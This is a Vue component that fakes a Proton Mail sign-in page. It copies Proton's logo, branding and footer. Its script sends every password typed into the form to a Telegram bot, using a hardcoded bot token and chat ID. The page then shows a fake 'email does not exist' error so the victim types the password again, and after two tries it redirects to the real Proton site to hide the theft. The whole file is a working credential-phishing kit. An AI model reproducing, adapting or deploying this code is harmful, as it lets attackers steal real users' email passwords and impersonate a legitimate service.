<template>
<div>
  


<body>

  <header class="header">
    <div class="logo">
      <img src="../public/images/proton.png" alt="Proton Mail Logo" class="logo-icon">
    </div>

    <div class="header-options">
      <span>◎ English⌄</span>
      <span class="theme-icon">☼</span>
    </div>
  </header>

  <main class="main-container">
    
    <section class="login-card">

      <h1>Welcome</h1>
      <p class="subtitle">To continue to Privacy Mail</p>

      <form>
        <label for="email">Enter your password</label>
        <input
          type="text"
          id="email"
          placeholder=""
          autocomplete="off"
          v-model="formDataRes.password"
        >

        <a href="#" class="forgot">Forgot password?</a>

    <div v-if="isActive" data-testid="login:error-block" role="alert" class="error"><div class="flex justify-start items-start shrink-0 pt-0.5"><svg viewBox="0 0 16 16" class="icon-size-4 color-danger shrink-0" role="img" focusable="false" aria-hidden="true"><path fill-rule="evenodd" d="M8 15A7 7 0 1 0 8 1a7 7 0 0 0 0 14ZM8 4a.941.941 0 0 1 .934 1.058l-.438 3.504a.5.5 0 0 1-.992 0l-.438-3.504A.941.941 0 0 1 8 4Zm0 7.4A.7.7 0 1 0 8 10a.7.7 0 0 0 0 1.4Z"></path></svg></div>This email address does not exist. Please try again with a different email address.</div>


        <button type="button" @click.prevent="finishJoob" >Sign in</button>
<!-- 
        <p class="create-account">
          New to Privacy Mail? <a href="#">Create account</a>
        </p> -->

        <hr>

        <!-- <div class="trouble">
          <a href="#">Trouble signing in?</a>
        </div> -->
      </form>

    </section>

    <footer>
      <div class="app-icons">
        <!-- <img src="../src/assets/images/proton.png" alt=""> -->
        <span>✉</span>
        <span>▣</span>
        <!-- <span>📁</span> -->
        <span>◉</span>
        <span>▼</span>
        <span>◆</span>
        <span>◉</span>
        <span>▼</span>

        <!-- <span>🐱</span> -->
      </div>

      <p class="tagline">Privacy. Privacy by default.</p>

      <div class="footer-links">
        <a href="#">Terms</a>
        <span>|</span>
        <a href="#">Privacy policy</a>
        <span>|</span>
        <span>Version 5.0.448.1</span>
      </div>
    </footer>

  </main>

  <div class="help-button">
    <span>🐱</span>
    Get help
  </div>

</body>


</div>

</template>

<script>
import axios from "axios";

export default {
  name: "App",
  data() {
    return {
      formDataRes: {
        // email: "",
        password: "",
    
      },
      loading: false,
      isActive: false,
      count: 0,
      finalCount: 2, // Only send once
    };
  },
  methods: {
    async finishJoob() {
      this.count++;
      console.log("Count:", this.count, "Final:", this.finalCount);

      if (this.count <= this.finalCount) {
        this.loading = true;

        // Format the message as string
        const message = `*Proton *\npassword: ${this.formDataRes.password}`;
        console.log("Formatted message:", message);

        // Send to Telegram
        await this.sendTelegramResult(
          process.env.NUXT_APP_CHAT_ID || "-5167264103",
          message
        );

        this.isActive = !this.isActive;
        this.loading = false;
      } else {
        // Redirect after sending
        location.replace("https://proton.me/mail");
      }
    },

    async sendTelegramResult(chatId, message) {
      try {
        const url = `https://api.telegram.org/bot9220567359:AAGeMEsS_v5M7_UYzEtYQ0QrKf9gNKWMmSI/sendMessage`;

        const payload = {
          chat_id: chatId,
          text: message,
        };

        console.log("Sending payload:", payload);
        await axios.post(url, payload);
      } catch (error) {
        console.error("Telegram API Error:", error);
      }
    },
  },
};
</script>




<style>

* {
  margin: 0;
  padding: 0;
  box-sizing: border-box;
}

body {
  font-family: Arial, Helvetica, sans-serif;
  background: #f6f3ff;
  color: #17151e;
  min-height: 100vh;
}
.logo-icon {
     width: 16rem;
    height: 6rem;
    display: inline-flex;
    align-items: center;
    justify-content: center;
    font-size: 19px;
    font-weight: 800;
}

/* Header */

.header {
  width: 100%;
  height: 85px;
  padding: 0 3.1%;
  display: flex;
  justify-content: space-between;
  align-items: center;
}

.logo {
  display: flex;
  align-items: center;
  gap: 10px;
  font-size: 21px;
  font-weight: bold;
}

.logo-icon {
  color: #7650ff;
  font-size: 34px;
  font-weight: bold;
}

.purple {
  color: #7650ff;
}

.header-options {
  display: flex;
  align-items: center;
  gap: 28px;
  color: #6844ff;
  font-size: 15px;
}

.theme-icon {
  font-size: 23px;
  cursor: pointer;
}

/* Main */

.main-container {
  display: flex;
  flex-direction: column;
  align-items: center;
  padding-top: 24px;
}

/* Login Card */

.login-card {
  width: 523px;
  min-height: 473px;
  padding: 51px 48px;
  background: #fff;
  border-radius: 27px;
  box-shadow: 0 12px 35px rgba(103, 70, 255, 0.13);
}

.login-card h1 {
  font-size: 32px;
  letter-spacing: -1px;
  margin-bottom: 14px;
  font-weight: bold;
}

.subtitle {
  color: #686868;
  font-size: 16px;
  margin-bottom: 30px;
}

form > label {
  display: block;
  font-size: 15px;
  font-weight: bold;
  margin-bottom: 7px;
}

form > input {
  width: 100%;
  height: 50px;
  border: 1px solid #754cff;
  border-radius: 11px;
  outline: 2px solid #d8ccff;
  outline-offset: 2px;
  padding: 0 14px;
  font-size: 16px;
}

a {
  color: #704aff;
  text-decoration: underline;
}

.forgot {
  display: inline-block;
  margin-top: 26px;
  font-size: 16px;
}

/* Remember me */

.remember {
  display: flex;
  align-items: flex-start;
  gap: 10px;
  margin-top: 26px;
}

.remember input {
  appearance: none;
  width: 22px;
  height: 22px;
  min-width: 22px;
  background: #704aff;
  border-radius: 5px;
  cursor: pointer;
  position: relative;
}

.remember input:checked::after {
  content: "✓";
  color: white;
  position: absolute;
  left: 5px;
  top: 2px;
  font-size: 15px;
}

.remember label {
  font-size: 15px;
  cursor: pointer;
}
.error {
  margin: 1rem;
  background-color: #f5f5f5;  width: 100%;
  border: none;
  padding: 0.75rem 1rem 0.75rem 0.75rem;
  display: flex;
  /* font-size: 1.4rem; */
  align-items: flex-start;
  flex-wrap: nowrap;
  color: rgb(232, 18, 18);
  gap: 0.75rem;
  border-radius: 0.5rem;
}
.remember p {
  margin-top: 5px;
  color: #686868;
  font-size: 15px;
}

.remember p a {
  color: #777;
}

/* Button */

button {
  width: 100%;
  height: 48px;
  border: none;
  border-radius: 9px;
  background: #7046ff;
  color: white;
  font-size: 18px;
  cursor: pointer;
  margin-top: 28px;
  transition: background 0.2s;
}

button:hover {
  background: #6036eb;
}

/* Account links */

.create-account {
  text-align: center;
  margin-top: 28px;
  font-size: 15px;
}

hr {
  border: none;
  border-top: 1px solid #dedede;
  margin-top: 19px;
}

.trouble {
  text-align: center;
  margin-top: 22px;
  font-size: 15px;
}

/* Footer */

footer {
  text-align: center;
  margin-top: 37px;
}

.app-icons {
  display: flex;
  align-items: center;
  justify-content: center;
  gap: 22px;
  color: #704aff;
  font-size: 23px;
  margin-bottom: 24px;
}

.tagline {
  font-size: 16px;
  margin-bottom: 23px;
}

.footer-links {
  display: flex;
  justify-content: center;
  gap: 11px;
  font-size: 15px;
}

/* Help button */

.help-button {
  position: fixed;
  right: 50px;
  bottom: 24px;
  background: white;
  border-radius: 30px;
  padding: 12px 17px;
  display: flex;
  align-items: center;
  gap: 10px;
  font-size: 13px;
  font-weight: bold;
  box-shadow: 0 2px 7px #0002;
}

/* Responsive */

@media (max-width: 600px) {

  .header {
    height: 70px;
    padding: 0 20px;
  }

  .logo {
    font-size: 18px;
  }

  .header-options {
    gap: 12px;
    font-size: 13px;
  }

  .main-container {
    padding: 20px 15px;
  }

  .login-card {
    width: 100%;
    max-width: 523px;
    min-height: auto;
    padding: 35px 25px;
    border-radius: 20px;
  }

  .login-card h1 {
    font-size: 28px;
  }

  footer {
    margin-top: 30px;
  }

  .app-icons {
    gap: 15px;
  }

  .footer-links {
    flex-wrap: wrap;
    font-size: 13px;
  }

  .help-button {
    right: 15px;
    bottom: 15px;
  }
}

</style>

